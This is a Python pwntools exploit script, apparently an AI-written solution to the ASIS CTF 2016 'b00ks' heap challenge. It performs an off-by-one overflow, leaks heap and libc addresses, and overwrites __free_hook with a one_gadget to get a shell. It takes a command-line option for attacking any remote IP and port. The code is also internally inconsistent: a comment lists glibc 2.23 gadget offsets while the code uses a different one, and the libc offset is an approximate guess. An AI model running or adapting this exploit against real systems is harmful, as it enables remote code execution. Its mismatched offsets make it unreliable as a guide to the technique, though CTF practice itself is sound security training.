#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
================================================================================
ASIS CTF 2016 - b00ks Exploit (AI-Enhanced Version)
================================================================================

Target Binary: b00ks (64-bit ELF, x86-64)
Vulnerability Type: Off-by-One Null Byte Overflow + Arbitrary Write
Architecture: x86-64 (64-bit Linux)

Binary Protections:
    RELRO:      Full RELRO (GOT protected)
    Stack:      No canary found
    NX:         NX enabled
    PIE:        PIE enabled

Vulnerability Analysis:
    1. Off-by-one null byte overflow in author name (32 bytes + null)
    2. Information disclosure via unsorted bin leak
    3. Arbitrary write via forged book structure

Exploitation Strategy:
    1. Create author name with 32 'A's (triggers off-by-one)
    2. Create book 1 (normal size) and book 2 (large size 0x21000)
    3. Off-by-one corrupts book 1's size field
    4. Edit book 1 to forge fake book structure
    5. Change author name to update pointers
    6. Leak libc address from unsorted bin
    7. Calculate __free_hook and one_gadget addresses
    8. Write one_gadget to __free_hook
    9. Delete book 2 to trigger shell

Book Structure:
    struct book {
        int id;
        char *name;
        char *description;
        int size;
    };

Author: AI Security Analysis
Date: 2026-05-10
================================================================================
"""

from pwn import *
import argparse

context.arch = 'amd64'
context.os = 'linux'
context.log_level = 'info'

BINARY_PATH = './b00ks'


class B00ksExploit:
    """Exploit class for ASIS CTF 2016 b00ks"""

    def __init__(self, target=None, port=None, debug=False):
        self.target = target
        self.port = port
        self.debug = debug
        self.io = None
        self.libc = None
        self.libc_base = None

    def connect(self):
        """Establish connection"""
        if self.target and self.port:
            self.io = remote(self.target, self.port)
            self.libc = ELF('/lib/x86_64-linux-gnu/libc.so.6', checksec=False)
        else:
            self.io = process(BINARY_PATH)
            self.libc = ELF('/lib/x86_64-linux-gnu/libc.so.6', checksec=False)
            if self.debug:
                gdb.attach(self.io, '''
                    b *malloc
                    c
                ''')

    def create_author(self, name):
        """Set author name (triggers off-by-one if 32 bytes)"""
        self.io.readuntil(b"name: ")
        self.io.sendline(name)

    def create_book(self, name_size, name, des_size, des):
        """Create a new book"""
        self.io.readuntil(b"> ")
        self.io.sendline(b"1")
        self.io.readuntil(b": ")
        self.io.sendline(str(name_size).encode())
        self.io.readuntil(b": ")
        self.io.sendline(name)
        self.io.readuntil(b": ")
        self.io.sendline(str(des_size).encode())
        self.io.readuntil(b": ")
        self.io.sendline(des)

    def delete_book(self, book_id):
        """Delete a book"""
        self.io.readuntil(b"> ")
        self.io.sendline(b"2")
        self.io.readuntil(b": ")
        self.io.sendline(str(book_id).encode())

    def edit_book(self, book_id, new_des):
        """Edit book description"""
        self.io.readuntil(b"> ")
        self.io.sendline(b"3")
        self.io.readuntil(b": ")
        self.io.sendline(str(book_id).encode())
        self.io.readuntil(b": ")
        self.io.sendline(new_des)

    def print_book(self, book_id):
        """Print book details and return info"""
        self.io.readuntil(b"> ")
        self.io.sendline(b"4")
        self.io.readuntil(b": ")

        for i in range(book_id):
            book_id_ret = int(self.io.readline()[:-1])
            self.io.readuntil(b": ")
            book_name = self.io.readline()[:-1]
            self.io.readuntil(b": ")
            book_des = self.io.readline()[:-1]
            self.io.readuntil(b": ")
            book_author = self.io.readline()[:-1]

        return book_id_ret, book_name, book_des, book_author

    def change_author(self, name):
        """Change author name"""
        self.io.readuntil(b"> ")
        self.io.sendline(b"5")
        self.io.readuntil(b": ")
        self.io.sendline(name)

    def exploit(self):
        """Execute the exploit"""
        log.info("=" * 60)
        log.info("Starting ASIS CTF 2016 b00ks Exploit")
        log.info("=" * 60)

        # Step 1: Create author with 32 bytes (triggers off-by-one)
        log.info("Step 1: Creating author name (off-by-one trigger)...")
        self.create_author(b"A" * 32)

        # Step 2: Create two books
        # Book 1: normal size
        # Book 2: large size (0x21000 - will go to unsorted bin)
        log.info("Step 2: Creating books...")
        self.create_book(128, b"book1", 32, b"desc1")
        self.create_book(0x21000, b"book2", 0x21000, b"desc2")

        # Step 3: Leak book 1 address from author name overflow
        log.info("Step 3: Leaking book 1 address...")
        book_id_1, book_name, book_des, book_author = self.print_book(1)
        book1_addr = u64(book_author[32:32+6].ljust(8, b'\x00'))
        log.success(f"Book 1 address: {hex(book1_addr)}")

        # Step 4: Forge fake book structure
        log.info("Step 4: Forging fake book structure...")
        # Fake book: id=1, name_ptr=book1+0x38, des_ptr=book1+0x40, size=0xffff
        payload = p64(1) + p64(book1_addr + 0x38) + p64(book1_addr + 0x40) + p64(0xffff)
        self.edit_book(book_id_1, payload)

        # Step 5: Change author name to update pointers
        log.info("Step 5: Updating pointers via author name change...")
        self.change_author(b"A" * 32)

        # Step 6: Leak libc address from unsorted bin
        log.info("Step 6: Leaking libc address...")
        book_id_1, book_name, book_des, book_author = self.print_book(1)
        book2_name_addr = u64(book_name.ljust(8, b'\x00'))
        book2_des_addr = u64(book_des.ljust(8, b'\x00'))

        log.success(f"Book 2 name address: {hex(book2_name_addr)}")
        log.success(f"Book 2 description address: {hex(book2_des_addr)}")

        # Calculate libc base (offset may vary by libc version)
        # For Ubuntu GLIBC 2.23: offset is approximately 0x5b9010
        # For newer libc: need to adjust
        libc_offset = 0x5b9010  # Adjust based on libc version
        self.libc_base = book2_des_addr - libc_offset

        log.success(f"Libc base: {hex(self.libc_base)}")

        # Step 7: Calculate target addresses
        free_hook = self.libc_base + self.libc.symbols['__free_hook']
        # One gadget offsets (libc 2.23): 0x4527a, 0xf0364, 0xf1207
        # For newer libc, need to find different gadgets
        one_gadget = self.libc_base + 0x4f322  # Adjust based on libc version

        log.success(f"__free_hook: {hex(free_hook)}")
        log.success(f"One gadget: {hex(one_gadget)}")

        # Step 8: Write one_gadget to __free_hook
        log.info("Step 8: Writing one_gadget to __free_hook...")
        self.edit_book(1, p64(free_hook) * 2)
        self.edit_book(2, p64(one_gadget))

        # Step 9: Trigger shell
        log.info("Step 9: Triggering shell...")
        self.delete_book(2)

        log.success("Shell triggered!")
        return self.io

    def interactive(self):
        """Enter interactive mode"""
        self.io.interactive()


def main():
    parser = argparse.ArgumentParser(
        description='ASIS CTF 2016 b00ks Exploit',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
    Local exploitation:
        python3 exp_ai.py

    Remote exploitation:
        python3 exp_ai.py -t 192.168.1.1 -p 9999

    Debug mode:
        python3 exp_ai.py -d
        """
    )
    parser.add_argument('-t', '--target', help='Remote target IP')
    parser.add_argument('-p', '--port', type=int, help='Remote target port')
    parser.add_argument('-d', '--debug', action='store_true', help='Enable GDB debugging')

    args = parser.parse_args()

    exploit = B00ksExploit(args.target, args.port, args.debug)

    try:
        exploit.connect()
        exploit.exploit()
        exploit.interactive()
    except KeyboardInterrupt:
        log.info("Interrupted")
    except Exception as e:
        log.error(f"Exploit failed: {e}")
        raise


if __name__ == "__main__":
    main()
